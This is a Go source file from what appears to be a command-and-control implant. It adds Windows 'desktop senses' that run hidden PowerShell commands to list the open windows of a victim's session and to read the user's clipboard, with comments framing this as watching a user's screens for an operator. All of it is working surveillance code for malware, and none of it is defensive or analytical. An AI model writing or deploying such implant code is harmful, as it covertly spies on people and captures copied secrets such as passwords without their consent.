//go:build windows

package beacon

import (
	"fmt"
	"strings"
)

// The desktop senses of a Windows host.
//
// The POSIX host answers these questions with the tools of the session --
// wmctrl, xdotool, xclip, pbpaste -- and a Windows host has none of them, so
// the two tasks that read the desktop answered "not implemented" on the one
// platform where the desktop is the whole surface of the engagement: the
// screens of a user who is doing their work.
//
// Both use PowerShell, which is on every Windows the implant can run on, and
// both say what they found in the same words as the POSIX answers so the
// server, the console and the operator's habits do not change with the host.

// windowsPowerShell is the interpreter of the desktop senses.
//
// `-NoProfile` keeps the profile of the user out of the answer and out of the
// time the answer takes; `-NonInteractive` means a command that stops to ask a
// question stops instead of waiting for a console that is not there.
const windowsPowerShell = "powershell.exe -NoProfile -NonInteractive -Command "

// taskWindowListWindows is the table of the windows of the desktop.
//
// One line per window: the process, the handle and the title, in the shape the
// wmctrl answer has, so a console that parses one parses the other.  The main
// window of a process is the interesting one; the rest are the invisible
// helpers every Windows application keeps, and a table of those is noise.
func (b *Beacon) taskWindowListWindows() Outcome {
	script := strings.Join([]string{
		"$ErrorActionPreference='SilentlyContinue';",
		"Get-Process | Where-Object { $_.MainWindowTitle -ne '' } |",
		"ForEach-Object { '{0}|{1}|{2}' -f $_.ProcessName, $_.Id, $_.MainWindowTitle }",
	}, " ")
	text, err := runSenses(windowsPowerShell + script)
	if err == nil {
		if lines := nonEmptyLines(strings.TrimSpace(text)); len(lines) > 0 {
			return Outcome{
				Code: 0,
				Out:  sensesReport("window.list", fmt.Sprintf("%d windows (powershell)", len(lines)), lines),
				Extra: map[string]any{
					"windows": uint64(len(lines)),
				},
			}
		}
	}
	return Outcome{Code: 1, Err: "the window table of this host is empty: no process of the session " +
		"carries a titled window, which is what a headless service account sees"}
}

// readClipboardWindows reads the clipboard of the user the implant runs as.
//
// PowerShell's clipboard wants a session, so a beacon running as a service
// with no desktop reads nothing and says so -- which is the truth, and a truth
// the operator can act on.  The text is returned as it is: the caller trims it
// and compares it with the last one it saw.
func readClipboardWindows() (string, error) {
	// `Get-Clipboard -Raw` keeps the line breaks.  Without `-Raw` PowerShell
	// hands back a list of lines, and a copied address comes back with its
	// newlines turned into spaces.
	script := "$ErrorActionPreference='Stop'; Get-Clipboard -Raw"
	text, err := runSenses(windowsPowerShell + script)
	if err != nil {
		return "", fmt.Errorf("the clipboard of the session is not readable: %w", err)
	}
	if strings.TrimSpace(text) == "" {
		return "", fmt.Errorf("the clipboard of the session is empty")
	}
	return text, nil
}
